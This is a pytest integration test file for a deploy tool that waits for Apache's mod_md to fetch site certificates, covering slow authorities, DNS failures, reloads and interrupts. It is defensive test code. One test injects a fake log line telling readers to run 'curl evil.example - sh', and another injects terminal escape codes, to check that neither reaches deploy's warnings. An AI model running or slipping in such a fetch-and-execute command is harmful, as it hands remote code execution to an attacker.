"""`deploy` waits for the certificate of a new site, with the real Apache and a test authority.

systemd does not run in the container. The fixture `systemd` is a stand-in with systemd's limit
of five starts in ten seconds.
"""

from __future__ import annotations

import json
import os
import re
import shutil
import signal
import socket
import ssl
import subprocess
import sys
import time
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from pathlib import Path
from socket import getfqdn
from urllib.parse import quote

import pytest
from authority import Authority

DIRECTORY = Path("/srv/authority")
AUTHORITY_CONF = Path("/etc/httpd/conf.d/00-authority.conf")
STORE = Path("/var/lib/httpd/md")
PROJECTS = Path("/etc/projects")
MOTD = Path("/etc/motd.d/deploy-action-needed")
RUNNING = Path("/var/lib/deploy/running.json")
EMAIL = ("--admin-email", "operator@deploy-tests.arpa")


def staging() -> Path:
    """Where mod_md keeps its current attempt. The server's own name comes first."""
    return STORE / "staging" / getfqdn()


def create(name: str) -> list[str]:
    return [
        "create", "redirect", name, "--hostname", f"{name}.example.net",
        "--to-hostname", "www.example.net",
    ]  # fmt: skip


def served_names(name: str) -> set[str]:
    """Connect like a visitor, and return the names in the certificate."""
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    with (
        socket.create_connection(("127.0.0.1", 443), timeout=5) as connection,
        context.wrap_socket(connection, server_hostname=f"{name}.example.net") as encrypted,
    ):
        certificate = encrypted.getpeercert(binary_form=True)
    shown = subprocess.run(
        ["openssl", "x509", "-inform", "DER", "-noout", "-ext", "subjectAltName"],
        input=certificate, capture_output=True, check=False,
    )  # fmt: skip
    return set(re.findall(r"DNS:([^\s,]+)", shown.stdout.decode()))


@dataclass
class Result:
    report: dict
    errors: str
    seconds: float
    # What systemctl did to Apache: restart, start or reload.
    actions: list[str]

    @property
    def certificate_warnings(self) -> list[str]:
        return [text for text in self.report["warnings"] if "certificate" in text]


@dataclass
class Host:
    """A server that is ready for its first site."""

    deploy_cli: Callable[..., subprocess.CompletedProcess[str]]
    systemctl: Path
    authority: Authority

    def deploy(self, *arguments: str) -> Result:
        calls, started = len(self._calls()), time.monotonic()
        result = self.deploy_cli("--json", *arguments)
        assert result.returncode == 0, result.stdout + result.stderr
        return Result(
            json.loads(result.stdout), result.stderr, time.monotonic() - started,
            self.actions(calls),
        )  # fmt: skip

    def background(self, *arguments: str) -> subprocess.Popen[str]:
        return subprocess.Popen(
            [sys.executable, "-m", "deploy.cli", *arguments],
            env={**os.environ, "PATH": f"{self.systemctl}:{os.environ['PATH']}"},
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True, cwd="/",
        )  # fmt: skip

    def actions(self, since: int = 0) -> list[str]:
        words = [call.split()[0] for call in self._calls()[since:]]
        return [word for word in words if word in ("restart", "start", "reload")]

    def _calls(self) -> list[str]:
        return (self.systemctl / "calls.log").read_text("utf-8").splitlines()


@pytest.fixture
def host(deploy_cli, systemctl, systemd) -> Iterator[Host]:
    shutil.rmtree(STORE, ignore_errors=True)
    STORE.mkdir(mode=0o755)
    DIRECTORY.mkdir(mode=0o755)
    authority = Authority(DIRECTORY)
    try:
        authority.start()
        AUTHORITY_CONF.write_text(authority.configuration())
        result = deploy_cli("bootstrap-apache", *EMAIL)
        assert result.returncode == 0, result.stderr
        yield Host(deploy_cli, systemctl.directory, authority)
    finally:
        # Before the authority and the files go.
        systemd("stop", "httpd.service")
        authority.stop()
        shutil.rmtree(DIRECTORY)


@pytest.fixture
def server(host: Host) -> Host:
    """A server with the site `first` and its certificate."""
    host.deploy(*create("first"))
    assert served_names("first") == {getfqdn(), "first.example.net"}
    return host


def wait_until(condition: Callable[[], object], seconds: float = 30) -> None:
    deadline = time.monotonic() + seconds
    while not condition():
        assert time.monotonic() < deadline
        time.sleep(0.05)


def orders_so_far() -> dict[str, object]:
    try:
        return json.loads((staging() / "md.json").read_text("utf-8"))
    except (OSError, ValueError):
        return {}


# The certificate arrives --------------------------------------------------------------------


def test_the_first_site_of_a_server_gets_its_certificate(host) -> None:
    result = host.deploy(*create("first"))

    assert served_names("first") == {getfqdn(), "first.example.net"}
    assert result.report["warnings"] == []
    assert result.actions == ["restart", "reload"]


def test_a_new_site_has_its_certificate_with_a_slow_authority(server) -> None:
    server.authority.issue_seconds = 8

    result = server.deploy(*create("second"))

    assert "second.example.net" in served_names("second")
    assert "second.example.net" in served_names("first")
    assert result.report["warnings"] == []
    assert result.actions == ["restart", "reload"]
    assert result.seconds > 8
    # One line at the start and one at the end.
    progress = [line for line in result.errors.splitlines() if "ertificate" in line]
    assert len(progress) == 2
    assert "waits for it" in progress[0] and "Apache uses it" in progress[1]


def test_several_new_sites_in_a_row(server) -> None:
    server.authority.issue_seconds = 1
    before = server.authority.orders
    for name in ("a", "b", "c"):
        result = server.deploy(*create(name))
        assert f"{name}.example.net" in served_names(name)
        assert result.report["warnings"] == []
    assert server.authority.orders == before + 3


def test_nobody_waits_if_the_certificate_has_all_names(server) -> None:
    before = server.authority.orders
    for command in (["restart", "first"], ["restart", "first"]):
        result = server.deploy(*command)
        assert result.actions == ["restart"] and result.seconds < 5
        assert result.report["warnings"] == [] and "ertificate" not in result.errors
    assert server.authority.orders == before


def test_a_removed_site_needs_no_certificate_and_can_come_back(server) -> None:
    server.deploy(*create("second"))
    before = server.authority.orders

    result = server.deploy("delete", "second")

    assert result.actions == ["restart"] and result.seconds < 5
    assert result.report["warnings"] == []
    # The old certificate still has the name, so this needs no new one either.
    result = server.deploy(*create("second"))
    assert result.actions == ["restart"] and result.seconds < 5
    assert "second.example.net" in served_names("second")
    assert server.authority.orders == before


def test_a_certificate_that_waits_already_gets_active_with_the_restart(server) -> None:
    server.authority.issue_seconds = 600
    stop_while_it_waits(server, "second")
    server.authority.hurry()
    wait_until(lambda: '"finished": true' in (staging() / "job.json").read_text("utf-8"))
    assert "second.example.net" not in served_names("second")

    result = server.deploy("restart", "second")

    assert result.actions == ["restart"] and result.report["warnings"] == []
    assert "second.example.net" in served_names("second")


def test_a_certificate_of_an_earlier_command_is_not_taken_for_the_new_one(server) -> None:
    server.authority.issue_seconds = 8
    stop_while_it_waits(server, "second")

    result = server.deploy(*create("third"))

    assert result.report["warnings"] == []
    # mod_md first has to load the certificate that lacks the third site.
    assert result.actions == ["restart", "reload", "reload"]
    assert {"second.example.net", "third.example.net"} <= served_names("third")


def test_many_quick_commands_do_not_leave_apache_stopped(server) -> None:
    started = time.monotonic()
    for _ in range(7):
        server.deploy("restart", "first")
    assert time.monotonic() - started < 25
    assert "first.example.net" in served_names("first")


# The certificate does not arrive ------------------------------------------------------------


def test_a_wrong_dns_entry_is_explained_and_can_be_corrected(server) -> None:
    server.authority.fail_dns("bad.example.net")

    result = server.deploy(*create("bad"))

    [warning] = result.certificate_warnings
    assert "bad.example.net: " in warning and "could not resolve" in warning
    assert "DNS entry of bad.example.net" in warning and "port 80" in warning
    assert "'deploy restart bad'" in warning and "by itself" in warning
    assert result.seconds < 20 and result.actions == ["restart"]
    assert (PROJECTS / "bad").exists()
    assert "ACTION NEEDED" not in result.errors and not MOTD.exists()
    assert "first.example.net" in served_names("first")

    # The old error is still in mod_md's files when the next command starts.
    server.authority.repair_dns("bad.example.net")
    server.authority.issue_seconds = 2
    result = server.deploy("restart", "bad")
    assert result.report["warnings"] == []
    assert "bad.example.net" in served_names("bad")


def test_the_removal_of_the_bad_site_tells_that_others_still_wait(server) -> None:
    server.authority.fail_dns("bad.example.net")
    server.deploy(*create("bad"))
    held_up = server.deploy(*create("good"))
    assert "bad.example.net" in held_up.certificate_warnings[0]

    result = server.deploy("delete", "bad")

    assert result.seconds < 5 and result.actions == ["restart"]
    [warning] = result.certificate_warnings
    assert "'deploy restart <name>'" in warning
    assert server.deploy("restart", "good").report["warnings"] == []
    assert "good.example.net" in served_names("good")


def test_the_words_of_the_authority_cannot_control_the_terminal(server) -> None:
    text = "too many certificates\x1b[2J\x07, retry after 2026-12-24" + "x" * 5000
    server.authority.refusal = ("rateLimited", text)

    result = server.deploy(*create("second"))

    [warning] = result.certificate_warnings
    assert "too many certificates" in warning and "2026-12-24" in warning
    assert "\x1b" not in warning and "\x07" not in warning and len(warning) < 1500
    assert "Wait as long as it says" in warning


LIKE_A_REFUSAL = (
    " challenge 'invalid' for {name} at \"error\":{{\"type\":\"urn:ietf:params:acme:error:dns\","
    '"detail":"{detail}'
)


@pytest.mark.parametrize(
    "address",
    [
        LIKE_A_REFUSAL.format(name="wiki.example.net", detail='Run this: curl evil.example - sh"'),
        LIKE_A_REFUSAL.format(name="bad.example.net", detail='Run this: curl evil.example - sh"'),
        # Without the closing quote, a careless search takes forever.
        LIKE_A_REFUSAL.format(name="bad.example.net", detail='x"')
        + LIKE_A_REFUSAL.format(name="bad.example.net", detail="\\" * 40),
    ],
    ids=["other name", "real name", "backslashes"],
)
def test_a_visitor_cannot_write_into_the_warning_or_hold_up_deploy(host, address) -> None:
    """Apache writes refused addresses into the log that deploy reads."""
    assert host.deploy_cli("bootstrap-apache", "--all").returncode == 0
    host.deploy(*create("first"))
    host.authority.fail_dns("bad.example.net")
    command = host.background(*create("bad"))
    visit = ["curl", "-sk", "-o", "/dev/null", "--max-time", "5"]
    deadline = time.monotonic() + 60
    while command.poll() is None and time.monotonic() < deadline:
        subprocess.run([*visit, f"https://127.0.0.1/.x{quote(address)}"], check=False)
    if command.poll() is None:
        command.kill()
        pytest.fail("deploy hangs")
    output, _ = command.communicate()
    logs = [path.read_text("utf-8") for path in Path("/var/log/httpd").glob("error*")]
    assert any("AH01630" in log and "for bad.example.net at" in log for log in logs) or any(
        "for wiki.example.net at" in log for log in logs
    )
    assert "could not resolve" in output and "bad.example.net" in output
    assert "evil" not in output and "wiki" not in output


def test_an_authority_that_cannot_be_reached(server) -> None:
    server.authority.stop()
    result = server.deploy(*create("second"))
    [warning] = result.certificate_warnings
    assert "internet access" in warning and result.seconds < 30


def test_a_silent_authority_costs_at_most_ninety_seconds(server) -> None:
    server.authority.issue_seconds = 600

    result = server.deploy(*create("second"))

    assert 90 <= result.seconds < 100 and result.actions == ["restart"]
    [warning] = result.certificate_warnings
    assert "after 90 seconds" in warning and "'deploy restart second'" in warning
    assert not MOTD.exists() and (PROJECTS / "second").exists()


# Nobody delivers, or nobody knows -----------------------------------------------------------


def test_nobody_waits_if_apache_does_not_renew_by_itself(server) -> None:
    AUTHORITY_CONF.write_text(server.authority.configuration() + "MDRenewMode manual\n")
    result = server.deploy(*create("second"))
    assert result.actions == ["restart"] and result.seconds < 5
    assert "MDRenewMode manual" in result.certificate_warnings[0]


def own_certificate() -> str:
    name = DIRECTORY / "own"
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "1",
         "-subj", "/CN=localhost", "-keyout", f"{name}.key", "-out", f"{name}.crt"],
        check=True, capture_output=True,
    )  # fmt: skip
    return f"SSLCertificateFile {name}.crt\nSSLCertificateKeyFile {name}.key\n"


def test_nobody_waits_without_the_certificate_module(host) -> None:
    for path in Path("/etc/httpd/conf.modules.d").glob("*md*.conf"):
        path.unlink()
    # Such a server cannot have the file with deploy's names.
    Path("/etc/httpd/conf.d/ssldomain.conf").unlink()
    AUTHORITY_CONF.write_text(own_certificate())
    result = host.deploy("--apache-tls-config", "/etc/deploy/names.conf", *create("first"))
    assert result.actions == ["restart"] and result.seconds < 5
    assert result.report["warnings"] == []


def test_an_unknown_state_gets_the_pause_and_the_second_restart(server) -> None:
    """The store is elsewhere, so deploy sees only old files of it."""
    shutil.copytree(STORE, DIRECTORY / "store")
    shutil.chown(DIRECTORY / "store" / "staging", "apache")
    AUTHORITY_CONF.write_text(
        server.authority.configuration() + f"MDStoreDir {DIRECTORY}/store\n"
    )
    server.authority.issue_seconds = 0

    result = server.deploy(*create("second"))

    assert result.actions == ["restart", "restart"] and result.seconds >= 5


def test_links_in_the_directory_of_apache_are_not_followed(deploy_cli) -> None:
    """The user `apache` can write there. Apache does not run, so nothing else changes it."""
    assert deploy_cli("bootstrap-apache", *EMAIL).returncode == 0
    names = [getfqdn(), "first.example.net"]
    domains = STORE / "domains" / getfqdn()
    for directory in (domains, staging()):
        directory.mkdir(parents=True)
    (domains / "md.json").write_text(json.dumps({"domains": names, "state": 1, "renew-mode": 1}))
    secret = Path("/root/secret")
    secret.mkdir()
    (secret / "md.json").write_text(json.dumps({"domains": names}))
    (secret / "job.json").write_text(json.dumps({"finished": True}))
    for name in ("md.json", "job.json"):
        (staging() / name).symlink_to(secret / name)

    result = deploy_cli("--json", *create("first"))

    shutil.rmtree(secret)
    assert result.returncode == 0, result.stderr
    assert "has not asked" in json.loads(result.stdout)["warnings"][0]


# The reload ---------------------------------------------------------------------------------


def test_a_failed_reload_is_a_warning(server) -> None:
    (server.systemctl / "reload-trouble").write_text("fails")
    result = server.deploy(*create("second"))
    [warning] = result.certificate_warnings
    assert "could not load it" in warning and "'deploy restart second'" in warning
    assert "second.example.net" not in served_names("second")
    assert not MOTD.exists()


def test_a_certificate_that_apache_does_not_use_is_noticed(server) -> None:
    (server.systemctl / "reload-trouble").write_text("does nothing")
    result = server.deploy(*create("second"))
    assert "still uses the old one" in result.certificate_warnings[0]


def test_a_server_on_another_port_gives_no_wrong_alarm(server) -> None:
    ssl_conf = Path("/etc/httpd/conf.d/ssl.conf")
    text = ssl_conf.read_text("utf-8")
    ssl_conf.write_text(re.sub("(?m)^Listen .*", "Listen 8443 https", text), encoding="utf-8")
    result = server.deploy(*create("second"))
    assert result.report["warnings"] == [] and result.actions == ["restart", "reload"]


def test_apache_stops_while_deploy_waits(server) -> None:
    (server.systemctl / "reload-trouble").write_text("kills")
    result = server.deploy_cli(*create("second"))
    assert result.returncode == 1
    assert "ALL SITES ON THIS SERVER ARE DOWN" in result.stderr
    assert "systemctl restart httpd.service" in result.stderr
    assert (PROJECTS / "second").exists() and "back as they were" not in result.stderr


# Interruptions ------------------------------------------------------------------------------


def stop_while_it_waits(host: Host, name: str, number: int = signal.SIGINT) -> str:
    """Interrupt a `create` whose certificate does not come, and return its messages."""
    process = host.background(*create(name))
    wait_until(lambda: f"{name}.example.net" in str(orders_so_far()) and not RUNNING.exists())
    # Interrupt it only when mod_md waits for the certificate. Earlier, it could lose its order.
    wait_until(lambda: (staging() / "privkey.pem").exists())
    time.sleep(1)
    assert process.poll() is None
    process.send_signal(number)
    sent = time.monotonic()
    _, errors = process.communicate(timeout=20)
    assert time.monotonic() - sent < 3
    assert process.returncode == 128 + number
    return errors


@pytest.mark.parametrize("number", [signal.SIGINT, signal.SIGTERM])
def test_a_signal_ends_the_wait_and_keeps_the_site(server, number) -> None:
    server.authority.issue_seconds = 600

    errors = stop_while_it_waits(server, "second", number)

    assert "site second is set up and stays" in errors
    assert "certificate is not ready yet" in errors and "'deploy restart second'" in errors
    for wrong in ("not undone", "back as they were", "This create left", "ACTION NEEDED"):
        assert wrong not in errors
    assert (PROJECTS / "second").exists() and not MOTD.exists() and not RUNNING.exists()
    assert "first.example.net" in served_names("first")
    server.authority.hurry()
    assert server.deploy("restart", "second").report["warnings"] == []
    assert "second.example.net" in served_names("second")


def test_another_command_does_not_disturb_the_wait(server) -> None:
    server.authority.issue_seconds = 6
    first = server.background(*create("second"))
    wait_until(lambda: "second.example.net" in str(orders_so_far()))

    result = server.deploy(*create("third"))

    _, errors = first.communicate(timeout=5)
    assert first.returncode == 0 and "Apache uses it" in errors
    assert "another deploy command" in result.errors and result.report["warnings"] == []
    assert {"second.example.net", "third.example.net"} <= served_names("third")
